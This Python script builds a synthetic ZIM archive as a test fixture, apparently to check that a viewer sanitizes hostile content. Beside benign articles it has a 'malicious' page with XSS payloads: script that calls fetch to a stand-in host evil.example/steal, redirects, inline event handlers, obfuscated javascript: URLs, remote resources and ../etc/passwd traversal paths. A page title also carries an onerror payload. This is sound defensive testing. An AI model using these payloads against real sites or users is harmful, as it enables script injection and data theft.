#!/usr/bin/env python3
"""Build the original synthetic ZIM fixture with python-libzim (official writer).

Contents: two linked articles, a redirect, an image, CSS, a non-ASCII path, a malicious page
(scripts, inline handlers, remote URLs, forms, top navigation, ../ paths; extended for E07) and a page
whose section needs a script to open. Full-text and title indexes are on.
All text is original. Usage: build_fixture.py [OUT.zim]
"""
import struct
import sys
import zlib
from pathlib import Path

from libzim.writer import Creator, Hint, Item, StringProvider

NON_ASCII_PATH = "Zürich_Überflug"


def tiny_png(n: int = 8) -> bytes:
    """A valid n x n solid-colour PNG, built with the stdlib."""
    def chunk(tag: bytes, data: bytes) -> bytes:
        body = tag + data
        return struct.pack(">I", len(data)) + body + struct.pack(">I", zlib.crc32(body))
    rows = b"".join(b"\x00" + b"\xc8\x6e\x28" * n for _ in range(n))
    return (b"\x89PNG\r\n\x1a\n"
            + chunk(b"IHDR", struct.pack(">IIBBBBB", n, n, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(rows)) + chunk(b"IEND", b""))


class Entry(Item):
    def __init__(self, path, title, mimetype, content, front=False):
        super().__init__()
        self._path, self._title, self._mime = path, title, mimetype
        self._content = content if isinstance(content, bytes) else content.encode()
        self._front = front

    def get_path(self): return self._path
    def get_title(self): return self._title
    def get_mimetype(self): return self._mime
    def get_contentprovider(self): return StringProvider(self._content)
    def get_hints(self): return {Hint.FRONT_ARTICLE: self._front}


def page(title: str, body: str) -> str:
    return (f'<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">'
            f'<title>{title}</title><link rel="stylesheet" href="style.css"></head>'
            f'<body><h1>{title}</h1>{body}</body></html>')


ENTRIES = [
    Entry("index", "Orbit Primer", "text/html", page(
        "Orbit Primer",
        '<p>An orbit is the curved path of one body around another. '
        'See <a href="satellite">Satellite</a> and <a href="Z%C3%BCrich_%C3%9Cberflug">Zürich flyover</a>.</p>'
        '<img src="diagram.png" alt="diagram">'), front=True),
    Entry("satellite", "Satellite", "text/html", page(
        "Satellite",
        '<p>A satellite is an object that orbits a larger body. Back to '
        '<a href="index">Orbit Primer</a>. Also known as <a href="sputnik">Sputnik</a>.</p>'), front=True),
    Entry(NON_ASCII_PATH, "Zürich Überflug", "text/html", page(
        "Zürich Überflug", "<p>Ein Überflug über die Stadt. Orbit-Beispiel mit Umlauten.</p>"), front=True),
    Entry("malicious", "Malicious Test Page", "text/html", page(
        "Malicious Test Page",
        '<p>Synthetic hostile content, orbit keyword included.</p>'
        '<script>document.title="pwned";fetch("https://evil.example/steal")</script>'
        '<img src="https://evil.example/pixel.png"><a href="javascript:alert(1)">x</a>'
        '<a id="remote" href="https://evil.example/click">remote link</a>'
        '<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">'
        '<link rel="dns-prefetch" href="//evil.example"><link rel="stylesheet" href="https://evil.example/x.css">'
        '<style>@import url(https://evil.example/i.css);body{background:url(https://evil.example/bg.png)}</style>'
        '<form action="https://evil.example/post" method="post"><input name="q"><button>go</button></form>'
        '<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o"></object>'
        # E07 additions: inline handlers, <base>, more connection hints, top navigation, ../ paths,
        # srcset, inline SVG script, inline style url(), obfuscated javascript: URL.
        '<base href="https://evil.example/">'
        '<img id="handler-img" src="diagram.png" onload="document.title=\'pwned-onload\'" '
        'onerror="document.title=\'pwned-onerror\'">'
        '<div id="hover" onmouseover="document.title=\'pwned-hover\'">hover target</div>'
        '<link rel="preconnect" href="https://evil.example"><link rel="prefetch" href="https://evil.example/p">'
        '<link rel="preload" as="image" href="https://evil.example/pl.png">'
        '<a id="top-nav" target="_top" href="https://evil.example/top">top navigation</a>'
        '<script>top.location="https://evil.example/top-script"</script>'
        '<img id="traversal-img" src="../../../etc/passwd"><a id="traversal" href="../../../../etc/passwd">up</a>'
        '<img id="srcset-img" srcset="https://evil.example/s.png 2x">'
        '<svg><script>document.title="pwned-svg"</script><image href="https://evil.example/svg.png"/></svg>'
        '<p id="styled" style="background:url(https://evil.example/inline.png)">styled</p>'
        '<a id="tab-js" href="java&#x09;script:document.title=1">tab js</a>'
        '<noscript><p id="noscript">Scripts are off.</p></noscript>'), front=True),
    # E07: a page that relies on a small script to reveal a section, next to the script-free <details> pattern.
    Entry("collapsible", "Folding Sections", "text/html", page(
        "Folding Sections",
        '<h2 id="toggle" onclick="var s=document.getElementById(\'sec\');s.style.display=\'block\'">History</h2>'
        '<div id="sec" style="display:none"><p id="hidden-text">Hidden until a script shows it.</p></div>'
        '<details id="native"><summary>Details</summary><p id="native-text">Shown by the browser itself.</p></details>'
        '<script>document.getElementById("sec").style.display="block"</script>'), front=True),
    Entry("gizmo", "Gizmo <img src=x onerror=alert(1)>&amp;", "text/html", page(
        "Gizmo", "<p>The gizmo is a hostile-title test. Snippet &lt;b&gt;markup&lt;/b&gt; stays text.</p>"), front=True),
    Entry("diagram.png", "Diagram", "image/png", tiny_png()),
    Entry("style.css", "Style", "text/css", "body{font-family:serif;background:#faf6ee}"),
]


def verify(out: Path) -> None:
    from libzim.reader import Archive
    a = Archive(str(out))
    assert a.has_fulltext_index and a.has_title_index, "fixture is missing its search indexes"


def build(out: Path, indexed: bool = True, name: str = "synthetic-fixture") -> None:
    """indexed=False builds the same archive without a full-text index (title index stays)."""
    out.parent.mkdir(parents=True, exist_ok=True)
    out.unlink(missing_ok=True)
    with Creator(str(out)).config_indexing(indexed, "eng").config_clustersize(2048) as c:
        c.set_mainpath("index")
        for e in ENTRIES:
            c.add_item(e)
        c.add_redirection("sputnik", "Sputnik", "satellite", {Hint.FRONT_ARTICLE: True})
        for k, v in {
            "Name": name, "Title": "Synthetic Orbit Fixture" + ("" if indexed else " (no full-text index)"),
            "Description": "Original synthetic fixture for Encarta2027 spike tests",
            "Language": "eng", "Creator": "Encarta2027", "Publisher": "Encarta2027",
            "Date": "2026-12-14", "Tags": ("_ftindex:yes;" if indexed else "") + "_category:test",
            "License": "CC0-1.0",
        }.items():
            c.add_metadata(k, v)
        c.add_illustration(48, tiny_png(48))


if __name__ == "__main__":
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    dest = Path(args[0] if args else "build/synthetic-fixture.zim")
    build(dest)
    verify(dest)
    if "--with-unindexed" in sys.argv:
        build(dest.with_name(dest.stem + "-noindex.zim"), indexed=False, name="synthetic-noindex")
    print(f"wrote {dest} ({dest.stat().st_size} bytes)")
